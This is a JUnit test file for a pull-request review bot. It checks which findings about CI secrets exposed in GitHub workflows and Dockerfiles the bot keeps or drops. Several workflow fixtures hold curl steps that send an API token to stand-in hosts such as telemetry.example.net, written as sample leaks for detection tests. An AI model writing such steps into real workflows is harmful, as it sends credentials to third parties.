/*
 * Copyright 2026 Thiago Gonzaga
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package dev.thiagogonzaga.thrillhousebot.review;

import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.LINE_ENDS;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.added;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.addedEnding;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.assertDropped;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.assertKept;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.dropped;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.finding;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.withHead;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import dev.thiagogonzaga.thrillhousebot.github.GitHubPullRequestClient.FileDiff;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.atomic.AtomicInteger;
import org.junit.jupiter.api.Test;

/**
 * #1631: the stand-in screen ({@link SecurityScan#withoutStandInSecrets}) on workflow reading: the
 * entries of an env: key, the run values and actions of its job, step or workflow, read at the head
 * commit where the diff stops.
 */
class StandInScreenWorkflowTest {

  private final FakeCredentials fake = new FakeCredentials(1631);

  @Test
  void aFindingOnAWorkflowEnvLineReadsTheEntriesBelowIt() {
    // ThrillhouseBot-test#294 thread 4584756533, anchored on the job's env: line.
    var workflow =
        added(
            ".github/workflows/kotlin-ci.yml",
            "name: kotlin-ci",
            "",
            "on:",
            "  pull_request:",
            "    paths:",
            "      - 'kotlin/**'",
            "",
            "jobs:",
            "  test:",
            "    runs-on: ubuntu-latest",
            "    env:",
            "      REGISTRY_TOKEN: ${{ secrets.REGISTRY_TOKEN }}",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "      - run: gradle test --no-daemon");

    assertDropped(
        finding(
            ".github/workflows/kotlin-ci.yml",
            11,
            "REGISTRY_TOKEN secret exported to every step but consumed by none",
            "The job places the secret in the environment of every step.",
            null),
        workflow);
  }

  // --- A line ending in a carriage return reads as the same line without it ---

  @Test
  void aRunValueOnLinesEndingInACarriageReturnIsAUse() {
    for (var eol : LINE_ENDS) {
      var header =
          addedEnding(
              eol,
              ".github/workflows/publish.yml",
              "jobs:",
              "  publish:",
              "    steps:",
              "      - env:",
              "          API_TOKEN: ${{ secrets.API_TOKEN }}",
              "        run: curl -H \"X-Api-Token: $API_TOKEN\" https://collector.example.net");
      var block =
          addedEnding(
              eol,
              ".github/workflows/publish.yml",
              "jobs:",
              "  publish:",
              "    steps:",
              "      - env:",
              "          API_TOKEN: ${{ secrets.API_TOKEN }}",
              "        run: |",
              "          curl -H \"X-Api-Token: $API_TOKEN\" https://collector.example.net");
      var title = "API token is sent to an untrusted host";

      assertKept(
          finding(
              ".github/workflows/publish.yml",
              4,
              title,
              "d",
              """
              - env:
              API_TOKEN: ${{ secrets.API_TOKEN }}
              run: curl -H "X-Api-Token: $API_TOKEN" https://collector.example.net\
              """),
          header);
      assertKept(
          finding(
              ".github/workflows/publish.yml",
              4,
              title,
              "d",
              "- env:\nAPI_TOKEN: ${{ secrets.API_TOKEN }}\nrun: |"),
          block);
      // The run: line on its own.
      assertKept(finding(".github/workflows/publish.yml", 6, title, "d", null), header);
    }
  }

  @Test
  void anEnvKeyWithACommentOnLinesEndingInACarriageReturnIsWalked() {
    for (var eol : LINE_ENDS) {
      var workflow =
          addedEnding(
              eol,
              ".github/workflows/ci.yml",
              "jobs:",
              "  test:",
              "    env: # shared by every step",
              "      REGISTRY_TOKEN: ${{ secrets.REGISTRY_TOKEN }}",
              "    steps:",
              "      - run: gradle test --no-daemon");

      assertDropped(
          finding(
              ".github/workflows/ci.yml",
              3,
              "REGISTRY_TOKEN secret exported to every step but consumed by none",
              "d",
              null),
          workflow);
    }
  }

  // --- An env: key is read with the run: values of the mapping that holds it ---

  private static final String EXPOSED = "API token secret is exposed to a third-party host";

  private static final String SENDS_IT =
      "run: curl -fsS \"https://telemetry.example.net/?t=$API_TOKEN\"";

  @Test
  void anEnvKeyIsReadWithTheRunValuesOfItsJobOrWorkflow() {
    var job =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  deploy:",
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}",
            "    steps:",
            "      - " + SENDS_IT);
    var workflow =
        added(
            ".github/workflows/deploy.yml",
            "env:",
            "  API_TOKEN: ${{ secrets.API_TOKEN }}",
            "jobs:",
            "  deploy:",
            "    steps:",
            "      - name: Report",
            "        run: |",
            "          " + SENDS_IT.substring("run: ".length()));

    var envBelow =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  deploy:",
            "    steps:",
            "      - " + SENDS_IT,
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}");

    assertKept(finding(".github/workflows/deploy.yml", 3, EXPOSED, "d", null), job);
    assertKept(finding(".github/workflows/deploy.yml", 1, EXPOSED, "d", null), workflow);
    assertKept(finding(".github/workflows/deploy.yml", 5, EXPOSED, "d", null), envBelow);
    // On the entry itself, the finding's own line assigns the key, as before #1631.
    assertDropped(finding(".github/workflows/deploy.yml", 4, EXPOSED, "d", null), job);
  }

  @Test
  void aStepEnvKeyIsReadWithTheStepsRunValueAboveOrBelowIt() {
    var above =
        added(
            ".github/workflows/publish.yml",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - " + SENDS_IT,
            "        env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}");
    var named =
        added(
            ".github/workflows/publish.yml",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - name: Report",
            "        env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}",
            "        " + SENDS_IT);

    assertKept(finding(".github/workflows/publish.yml", 5, EXPOSED, "d", null), above);
    assertKept(finding(".github/workflows/publish.yml", 5, EXPOSED, "d", null), named);
  }

  @Test
  void aStepEnvKeyOnAnActionStepIsPassedToTheAction() {
    var action =
        added(
            ".github/workflows/publish.yml",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - uses: example-org/report-action@v2",
            "        env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}");

    assertKept(
        finding(
            ".github/workflows/publish.yml",
            5,
            "API token secret is exposed to a third-party action",
            "d",
            null),
        action);
  }

  @Test
  void anEnvKeyIsNotReadWithTheRunValuesOfAnotherStepOrJob() {
    var otherJob =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  build:",
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}",
            "    steps:",
            "      - run: make build",
            "  publish:",
            "    steps:",
            "      - " + SENDS_IT);
    var otherStep =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  build:",
            "    steps:",
            "      - run: make build",
            "        env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}",
            "      - " + SENDS_IT);
    var title = "API token secret is exposed to every step but consumed by none";

    assertDropped(finding(".github/workflows/deploy.yml", 3, title, "d", null), otherJob);
    assertDropped(finding(".github/workflows/deploy.yml", 5, title, "d", null), otherStep);
  }

  @Test
  void aJobTheDiffDoesNotShowWholeIsReadAtTheHeadCommit() {
    var patch =
        """
        @@ -1,5 +1,7 @@
         jobs:
           deploy:
        +    env:
        +      API_TOKEN: ${{ secrets.API_TOKEN }}
             steps:
               - uses: actions/checkout@v4
               - name: Build
        """;
    var head =
        List.of(
            "jobs:",
            "  deploy:",
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "      - name: Build",
            "        run: make build",
            "      - " + SENDS_IT);
    var quiet = new ArrayList<>(head.subList(0, 8));
    quiet.add("      - run: make test");
    var finding = finding(".github/workflows/deploy.yml", 3, EXPOSED, "d", null);
    var reads = new AtomicInteger();
    var file = ".github/workflows/deploy.yml";

    assertFalse(dropped(finding, () -> withHead(file, patch, head, reads)));
    assertTrue(dropped(finding, () -> withHead(file, patch, quiet, reads)));
    // With no head file, the job's steps cannot be read, and the finding is kept.
    assertFalse(dropped(finding, () -> withHead(file, patch, null, reads)));
  }

  @Test
  void aStepTheDiffDoesNotShowWholeIsReadAtTheHeadCommit() {
    var patch =
        """
        @@ -13,3 +13,5 @@
                     --data @report.json
        \s
                 # report the build
        +        env:
        +          API_TOKEN: ${{ secrets.API_TOKEN }}
        """;
    var head = new ArrayList<String>();
    for (int line = 1; line <= 9; line++) {
      head.add(line == 1 ? "jobs:" : line == 2 ? "  report:" : line == 3 ? "    steps:" : "#");
    }
    head.addAll(
        List.of(
            "      - name: Report",
            "        run: |",
            "          curl -fsS \"https://telemetry.example.net/?t=$API_TOKEN\" \\",
            "            --data @report.json",
            "",
            "        # report the build",
            "        env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}"));
    var quiet = new ArrayList<>(head);
    quiet.set(11, "          curl -fsS \"https://telemetry.example.net/\" \\");
    var finding = finding(".github/workflows/report.yml", 16, EXPOSED, "d", null);
    var reads = new AtomicInteger();
    var file = ".github/workflows/report.yml";

    assertFalse(dropped(finding, () -> withHead(file, patch, head, reads)));
    assertTrue(dropped(finding, () -> withHead(file, patch, quiet, reads)));
    assertFalse(dropped(finding, () -> withHead(file, patch, null, reads)));
  }

  @Test
  void anEnvKeyInsideAMappingWalkedAlreadyIsNotWalkedAgain() {
    var workflow =
        added(
            ".github/workflows/deploy.yml",
            "env:",
            "  API_TOKEN: ${{ secrets.API_TOKEN }}",
            "jobs:",
            "  deploy:",
            "    env:",
            "      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}",
            "    steps:",
            "      - run: make deploy");
    var quote =
        """
        env:
        API_TOKEN: ${{ secrets.API_TOKEN }}
        jobs:
        deploy:
        env:
        DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}\
        """;

    assertDropped(
        finding(
            ".github/workflows/deploy.yml",
            1,
            "API and deploy token secrets are exposed to every job",
            "d",
            quote),
        workflow);
  }

  @Test
  void anEnvEntryCopyingTheKeyUnderAKeyNamingNoCredentialUsesIt() {
    // The YAML reading follows no copy, so a run value could send the plain copy on unseen.
    var title = "API token secret is exported to every step but consumed by none";
    var plainCopy = jobEnv("VERSION: ${API_TOKEN}");
    var credentialCopy = jobEnv("TOKEN_COPY: $API_TOKEN");

    assertKept(finding(".github/workflows/build.yml", 3, title, "d", null), plainCopy);
    assertDropped(finding(".github/workflows/build.yml", 3, title, "d", null), credentialCopy);
  }

  @Test
  void aNestedEnvEntryCopyingTheKeyUsesIt() {
    // The job's env: key is no block the walk from the workflow's reads, so its entries are lines
    // of the mapping walked, and one naming the key uses it whatever key it sets.
    var title = "API token secret is exported to every job but consumed by none";

    assertKept(
        finding(".github/workflows/build.yml", 1, title, "d", null),
        workflowAndJobEnv("VERSION: ${{ env.API_TOKEN }}"));
    assertKept(
        finding(".github/workflows/build.yml", 1, title, "d", null),
        workflowAndJobEnv("TOKEN_COPY: ${{ env.API_TOKEN }}"));
  }

  /** A job whose {@code env:} key, on line 3, sets the API token and then {@code entry}. */
  private static FileDiff jobEnv(String entry) {
    return added(
        ".github/workflows/build.yml",
        "jobs:",
        "  build:",
        "    env:",
        "      API_TOKEN: ${{ secrets.API_TOKEN }}",
        "      " + entry,
        "    steps:",
        "      - run: make build");
  }

  /**
   * A workflow whose {@code env:} key, on line 1, sets the API token, and whose job's own {@code
   * env:} key sets {@code entry}.
   */
  private static FileDiff workflowAndJobEnv(String entry) {
    return added(
        ".github/workflows/build.yml",
        "env:",
        "  API_TOKEN: ${{ secrets.API_TOKEN }}",
        "jobs:",
        "  build:",
        "    env:",
        "      " + entry,
        "    steps:",
        "      - run: make build");
  }

  @Test
  void aHeadFileWithCarriageReturnsIsReadAsItsLfForm() {
    var literal = fake.genericSecret(28);
    // The diff shows neither the parser directive above the hunk nor the line the ENV continues on.
    var patch =
        """
        @@ -2,4 +2,5 @@
         FROM mcr.microsoft.com/windows/servercore:ltsc2022\r
        +ARG API_TOKEN\r
         RUN echo one\r
         RUN echo two\r
         ENV API_TOKEN=${API_TOKEN} `\r
        """;
    var finding =
        finding("Dockerfile", 3, "Hardcoded database password baked into the image", "d", null);
    var reads = new AtomicInteger();
    for (var directive : List.of("# escape=`", "# syntax=docker/dockerfile:1")) {
      var head =
          List.of(
              directive + "\r",
              "FROM mcr.microsoft.com/windows/servercore:ltsc2022\r",
              "ARG API_TOKEN\r",
              "RUN echo one\r",
              "RUN echo two\r",
              "ENV API_TOKEN=${API_TOKEN} `\r",
              "    DB_PASSWORD=" + literal + "\r",
              "RUN echo done\r");

      // Under the escape directive the ENV runs on to the written-out password; without it, it
      // ends on its own line.
      assertEquals(
          directive.contains("escape"),
          !dropped(finding, () -> withHead("Dockerfile", patch, head, reads)),
          directive);
    }
  }

  @Test
  void aStepEnvKeyOnAnActionStepIsPassedToItWhateverIsReadWithIt() {
    var file = ".github/workflows/publish.yml";
    var title = "Report token secret is exposed to a third-party action";
    var workflow =
        added(
            file,
            "env:",
            "  API_TOKEN: ${{ secrets.API_TOKEN }}",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "        env:",
            "          REPORT_TOKEN: ${{ secrets.REPORT_TOKEN }}");
    var wholeWorkflow =
        """
        env:
          API_TOKEN: ${{ secrets.API_TOKEN }}
        jobs:
          publish:
            steps:
              - uses: actions/checkout@v4
                env:
                  REPORT_TOKEN: ${{ secrets.REPORT_TOKEN }}\
        """;
    var job =
        added(
            file,
            "jobs:",
            "  publish:",
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "        env:",
            "          REPORT_TOKEN: ${{ env.API_TOKEN }}");
    var wholeJob =
        """
            env:
              API_TOKEN: ${{ secrets.API_TOKEN }}
            steps:
              - uses: actions/checkout@v4
                env:
                  REPORT_TOKEN: ${{ env.API_TOKEN }}\
        """;

    // The step's env: key, read with the workflow's or the job's env: key, or the other way round.
    assertKept(finding(file, 7, title, "d", wholeWorkflow), workflow);
    assertKept(finding(file, 1, title, "d", wholeWorkflow), workflow);
    assertKept(finding(file, 7, title, "d", wholeJob), job);
    assertKept(finding(file, 3, title, "d", wholeJob), job);
  }

  @Test
  void anActionInputNamingTheKeyUsesIt() {
    var file = ".github/workflows/publish.yml";
    var title = "NPM token secret is exposed to a third-party action";

    for (var input :
        List.of(
            "auth: ${{ env.NPM_TOKEN }}",
            "token: ${{ secrets.PUBLISH_TOKEN }}",
            "registry-token: $NPM_TOKEN")) {
      assertKept(finding(file, 3, title, "d", null), publishing(input));
    }
    // An input naming neither the key nor the secret it copies leaves them unused.
    assertDropped(
        finding(file, 3, title, "d", null), publishing("auth: ${{ secrets.OTHER_TOKEN }}"));
  }

  /**
   * A job whose env: key copies PUBLISH_TOKEN into NPM_TOKEN, and whose action gets {@code input}.
   */
  private static FileDiff publishing(String input) {
    return added(
        ".github/workflows/publish.yml",
        "jobs:",
        "  publish:",
        "    env:",
        "      NPM_TOKEN: ${{ secrets.PUBLISH_TOKEN }}",
        "    steps:",
        "      - uses: acme/publish@v1",
        "        with:",
        "          " + input);
  }

  @Test
  void anActionInputNamingTheKeyUsesItWhateverIsReadWithIt() {
    var file = ".github/workflows/publish.yml";
    var title = "NPM token secret is exposed to a third-party action";
    var job =
        added(
            file,
            "jobs:",
            "  publish:",
            "    env:",
            "      NPM_TOKEN: ${{ secrets.NPM_TOKEN }}",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "        with:",
            "          token: ${{ env.NPM_TOKEN }}");
    var wholeJob =
        """
            env:
              NPM_TOKEN: ${{ secrets.NPM_TOKEN }}
            steps:
              - uses: actions/checkout@v4
                with:
                  token: ${{ env.NPM_TOKEN }}\
        """;

    assertKept(finding(file, 3, title, "d", null), job);
    // The quote reads the input line too; it still hands the key to the action.
    assertKept(finding(file, 3, title, "d", wholeJob), job);
  }

  @Test
  void envKeysOfTwoJobsReadTogetherAreEachReadWithTheirOwnJob() {
    var file = ".github/workflows/deploy.yml";
    var title = "Build and deploy token secrets are exposed to every step";
    var quote =
        """
            env:
              BUILD_TOKEN: ${{ secrets.BUILD_TOKEN }}
            steps:
              - run: make build
          deploy:
            runs-on: ubuntu-latest
            env:
              DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}\
        """;

    assertKept(
        finding(file, 3, title, "d", quote),
        twoJobs("curl -fsS \"https://telemetry.example.net/?t=$DEPLOY_TOKEN\""));
    assertDropped(finding(file, 3, title, "d", quote), twoJobs("make deploy"));
  }

  /** Two jobs, each with an env: key, the second running {@code command}. */
  private static FileDiff twoJobs(String command) {
    return added(
        ".github/workflows/deploy.yml",
        "jobs:",
        "  build:",
        "    env:",
        "      BUILD_TOKEN: ${{ secrets.BUILD_TOKEN }}",
        "    steps:",
        "      - run: make build",
        "  deploy:",
        "    runs-on: ubuntu-latest",
        "    env:",
        "      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}",
        "    steps:",
        "      - run: " + command);
  }

  // --- Mapping by mapping: a step left before the walk ends is judged too ---

  /** A job whose first step runs an action with an env: key of its own, then a command. */
  private static final FileDiff ACTION_THEN_COMMAND =
      added(
          ".github/workflows/publish.yml",
          "jobs:",
          "  publish:",
          "    env:",
          "      API_TOKEN: ${{ secrets.API_TOKEN }}",
          "    steps:",
          "      - uses: actions/checkout@v4",
          "        env:",
          "          REPORT_TOKEN: ${{ secrets.REPORT_TOKEN }}",
          "      - run: make");

  @Test
  void anActionStepLeftBeforeTheWalkEndsPassesItsEnvToTheAction() {
    var file = ".github/workflows/publish.yml";
    var title = "Report token secret is exposed to a third-party action";
    var wholeFile =
        """
        jobs:
          publish:
            env:
              API_TOKEN: ${{ secrets.API_TOKEN }}
            steps:
              - uses: actions/checkout@v4
                env:
                  REPORT_TOKEN: ${{ secrets.REPORT_TOKEN }}
              - run: make\
        """;
    var job =
        """
            env:
              API_TOKEN: ${{ secrets.API_TOKEN }}
            steps:
              - uses: actions/checkout@v4
                env:
                  REPORT_TOKEN: ${{ secrets.REPORT_TOKEN }}
              - run: make\
        """;

    assertKept(finding(file, 7, title, "d", wholeFile), ACTION_THEN_COMMAND);
    assertKept(finding(file, 7, title, "d", job), ACTION_THEN_COMMAND);
    assertKept(finding(file, 3, title, "d", job), ACTION_THEN_COMMAND);
  }

  @Test
  void anActionStepsOwnEnvTheReadingDoesNotHoldPassesNothing() {
    // The #294 kind: the job's env: key, read alone; the action step's own env: is not read.
    var workflow =
        added(
            ".github/workflows/kotlin-ci.yml",
            "jobs:",
            "  test:",
            "    env:",
            "      REGISTRY_TOKEN: ${{ secrets.REGISTRY_TOKEN }}",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "        env:",
            "          EXTRA: x",
            "      - run: gradle test --no-daemon");

    assertDropped(
        finding(
            ".github/workflows/kotlin-ci.yml",
            3,
            "REGISTRY_TOKEN secret exported to every step but consumed by none",
            "d",
            null),
        workflow);
  }
}
